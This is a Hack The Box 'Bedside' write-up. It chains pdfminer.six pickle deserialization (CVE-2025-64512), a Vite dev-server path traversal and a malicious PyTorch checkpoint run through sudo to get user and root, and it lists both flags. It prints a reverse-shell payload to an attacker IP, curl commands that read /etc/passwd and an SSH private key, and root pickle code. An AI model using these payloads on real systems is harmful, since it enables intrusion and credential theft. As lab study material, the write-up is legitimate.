# Bedside (HTB) — Solution Summary

- **Target:** 10.129.73.232 — `bedside.htb` / `research.bedside.htb`
- **OS:** Debian 13 host + Docker container (`data-wrangler`)
- **Difficulty:** Medium (Season 11)
- **Result:** user + root

## Flags

| Flag | Value |
|------|-------|
| user.txt (`developer`) | `1cdca0194d817c6bdc4f34e7f907ab06` |
| root.txt (`root`) | `7a925f1f66b71eb12d82b15e8be3de1a` |

## Attack chain

1. **Recon**
   - SSH (22) and Apache (80); port 3000 filtered externally.
   - Apache redirects to `bedside.htb`; `/etc/hosts`:
     `10.129.73.232 bedside.htb research.bedside.htb`
   - Virtual host `research.bedside.htb` hosts a file-upload portal.
   - Uploads trigger `X-Powered-By: pdfminer.six`.

2. **Initial foothold — pdfminer.six CMap pickle deserialization (CVE-2025-64512)**
   - The PDF `/Encoding` name is used as a CMap path; pdfminer appends `.pickle.gz`
     and unpickles it.
   - Uploaded a gzipped pickle named `shellx1.pickle.gz`:
     ```python
     class RCE:
         def __reduce__(self):
             return (os.system, ("bash -c 'bash -i >& /dev/tcp/10.10.14.76/4444 0>&1'",))
     ```
   - Uploaded a crafted PDF whose font object had:
     ```
     /Encoding /#2f#76#61#72#2f#77#77#77#2f#72#65#73#65#61#72#63#68#2e#62#65#64#73#69#64#65#2e#68#74#62#2f#75#70#6c#6f#61#64#73#2f#73#68#65#6c#6c#78#31
     ```
     i.e. `/var/www/research.bedside.htb/uploads/shellx1`.
   - Result: shell as `datawrangler` inside the `data-wrangler` container.
   - **Important:** pdfminer caches CMaps by name — use a new name for each trigger.

3. **Container / host enumeration**
   - `/.dockerenv` present; `/datastore` is the host's `/dev/sda4` bind-mounted.
   - Container uses host networking, so `127.0.0.1:3000` reaches the host's Vite dev server.

4. **Vite dev-server arbitrary file read**
   - From the container:
     ```
     curl -s --path-as-is http://127.0.0.1:3000/../../../../etc/passwd
     ```
     worked.
   - Read `developer`'s private key:
     ```
     curl -s --path-as-is http://127.0.0.1:3000/../../../../home/developer/.ssh/id_rsa | base64 -w0
     ```
   - SSH:
     ```
     ssh -i developer_id_rsa developer@10.129.73.232
     ```
   - `~/user.txt` → **user flag**.

5. **Privilege escalation — sudo + malicious PyTorch checkpoint**
   - `sudo -n -l`:
     ```
     (ALL) NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py
     ```
   - Trainer loads the newest checkpoint from `/datastore/checkpoints` with MONAI
     `CheckpointLoader` (PyTorch 2.5.0+cpu → unsafe pickle load).
   - `/datastore` (770 datawrangler:dataops) blocked `developer`.
   - From the container shell (as `datawrangler`):
     ```
     echo "<1x1 png b64>" | base64 -d > /datastore/processed/dummy.png
     chmod 755 /datastore
     chmod 777 /datastore/checkpoints
     ```
   - As `developer`, wrote a malicious checkpoint:
     ```python
     class RCE:
         def __reduce__(self):
             return (os.system, ("cp /root/root.txt /datastore/root_flag.txt && chmod 644 /datastore/root_flag.txt",))
     torch.save({"model": RCE()}, "/datastore/checkpoints/pwn.pt")
     ```
   - `touch /datastore/checkpoints/pwn.pt` so it is the newest checkpoint.
   - Triggered:
     ```
     sudo -n /usr/bin/python3 /opt/trainer/bedside_trainer.py
     ```
   - The checkpoint was deserialized as root: `/datastore/root_flag.txt` →
     **root flag** (also got a root reverse shell).

## Credentials / access

| Principal | Access |
|-----------|--------|
| `datawrangler` | RCE in container via pdfminer CMap pickle |
| `developer` | SSH key read through Vite path traversal |
| `root` | malicious PyTorch checkpoint loaded by sudo trainer |

## Cleanup note

Machine state was changed: `/datastore` permissions were relaxed, `/datastore/processed/dummy.png`,
`/datastore/checkpoints/pwn.pt`, and `/datastore/root_flag.txt` were created. Reset the HTB
machine to restore the original state.
